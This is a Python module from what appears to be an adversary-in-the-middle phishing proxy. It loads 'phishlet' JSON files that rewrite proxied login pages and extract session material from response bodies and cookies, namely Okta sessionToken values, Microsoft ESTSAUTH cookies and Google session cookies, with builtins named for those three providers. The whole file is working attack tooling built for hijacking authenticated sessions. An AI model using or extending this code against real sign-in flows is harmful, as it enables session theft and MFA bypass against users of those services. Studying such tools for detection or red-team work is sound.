"""AiTM phishlets: per-IdP body sub-filters and token extractors.

A phishlet (JSON) declares regex substitutions applied to upstream bodies
after the generic host rewrite, and extractors that pull session material
out of response bodies/Set-Cookie headers (Okta ``sessionToken`` JSON,
Microsoft ESTSAUTH cookies, Google session cookies...). Replacement strings
support ``{pub_origin}``, ``{pub_host}``, ``{up_origin}``, ``{up_host}`` and
``{pub_origin_escaped}`` (JSON-escaped ``https:\\/\\/host`` form).
"""
from __future__ import annotations

import fnmatch
import json
import re
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any

BUILTIN_DIR = Path(__file__).with_name("builtins")


@dataclass
class SubFilter:
    pattern: re.Pattern[str]
    replacement: str
    hosts: list[str] = field(default_factory=list)

    def host_ok(self, up_host: str) -> bool:
        return not self.hosts or any(fnmatch.fnmatch(up_host, h) for h in self.hosts)


@dataclass
class Extractor:
    name: str
    source: str            # body | cookie | set-cookie
    pattern: re.Pattern[str]
    hosts: list[str] = field(default_factory=list)

    def host_ok(self, up_host: str) -> bool:
        return not self.hosts or any(fnmatch.fnmatch(up_host, h) for h in self.hosts)


class Phishlet:
    def __init__(self, data: dict[str, Any]) -> None:
        if not isinstance(data, dict):
            raise ValueError("phishlet must be a JSON object")
        self.name = str(data.get("name") or "custom")

        def _hosts(raw: Any, where: str) -> list[str]:
            if raw is None:
                return []
            if not isinstance(raw, list) or not all(isinstance(h, str) for h in raw):
                raise ValueError(f"{where}: hosts must be a list of strings")
            return [h.lower() for h in raw]

        def _compile(pattern: Any, where: str) -> re.Pattern[str]:
            if not isinstance(pattern, str) or not pattern:
                raise ValueError(f"{where}: pattern must be a non-empty string")
            try:
                return re.compile(pattern)
            except re.error as exc:
                raise ValueError(f"{where}: invalid regex {pattern!r}: {exc}") from exc

        raw_filters = data.get("sub_filters") or []
        raw_extractors = data.get("extractors") or []
        if not isinstance(raw_filters, list) or not isinstance(raw_extractors, list):
            raise ValueError("phishlet sub_filters/extractors must be lists")
        self.sub_filters = []
        for i, f in enumerate(raw_filters):
            if not isinstance(f, dict):
                raise ValueError(f"phishlet {self.name} sub_filter[{i}] must be an object")
            self.sub_filters.append(SubFilter(
                _compile(f.get("pattern"), f"{self.name} sub_filter[{i}]"),
                str(f.get("replacement", "")), _hosts(f.get("hosts"), f"{self.name} sub_filter[{i}]")))
        self.extractors = []
        for i, e in enumerate(raw_extractors):
            if not isinstance(e, dict) or not e.get("name") or not isinstance(e.get("name"), str):
                raise ValueError(f"phishlet {self.name} extractor[{i}] needs a string name")
            source = str(e.get("source") or "body").lower()
            if source not in ("body", "cookie", "set-cookie"):
                raise ValueError(f"phishlet {self.name} extractor[{i}]: source must be body|cookie|set-cookie")
            self.extractors.append(Extractor(
                str(e["name"]), source,
                _compile(e.get("pattern"), f"{self.name} extractor[{i}]"),
                _hosts(e.get("hosts"), f"{self.name} extractor[{i}]")))

    @classmethod
    def from_dict(cls, data: dict[str, Any]) -> "Phishlet":
        return cls(data)

    def apply_text(self, text: str, up_host: str, variables: dict[str, str]) -> str:
        out = text
        for f in self.sub_filters:
            if not f.host_ok(up_host):
                continue
            repl = f.replacement
            for key, val in variables.items():
                repl = repl.replace("{" + key + "}", val)
            out = f.pattern.sub(repl, out)
        return out

    def extract(self, *, body: bytes, set_cookie_text: str, cookie_text: str,
                up_host: str) -> dict[str, str]:
        found: dict[str, str] = {}
        body_text = body.decode("utf-8", errors="replace") if body else ""
        for ex in self.extractors:
            if not ex.host_ok(up_host):
                continue
            haystack = {"body": body_text, "cookie": cookie_text,
                        "set-cookie": set_cookie_text}.get(ex.source, "")
            if not haystack:
                continue
            # Set-Cookie arrives as multiple header lines: search per line so
            # ^-anchored patterns match every cookie, not only the first.
            haystacks = haystack.splitlines() if ex.source == "set-cookie" else [haystack]
            matched = None
            for hs in haystacks:
                matched = ex.pattern.search(hs)
                if matched:
                    break
            if matched:
                value = ""
                if "value" in ex.pattern.groupindex and matched.group("value"):
                    value = matched.group("value")
                elif matched.groups():
                    # Prefer the last non-empty group (name, value) captures.
                    for g in reversed(matched.groups()):
                        if g:
                            value = g
                            break
                else:
                    value = matched.group(0)
                if value:
                    found[ex.name] = value
        return found


def load_phishlet(spec: str) -> Phishlet:
    p = Path(spec)
    if not p.exists():
        name = spec if spec.endswith(".json") else f"{spec}.json"
        candidate = BUILTIN_DIR / name
        if candidate.exists():
            p = candidate
        else:
            raise SystemExit(f"phishlet not found: {spec!r} (builtins: microsoft, okta, google)")
    return Phishlet(json.loads(p.read_text(encoding="utf-8")))
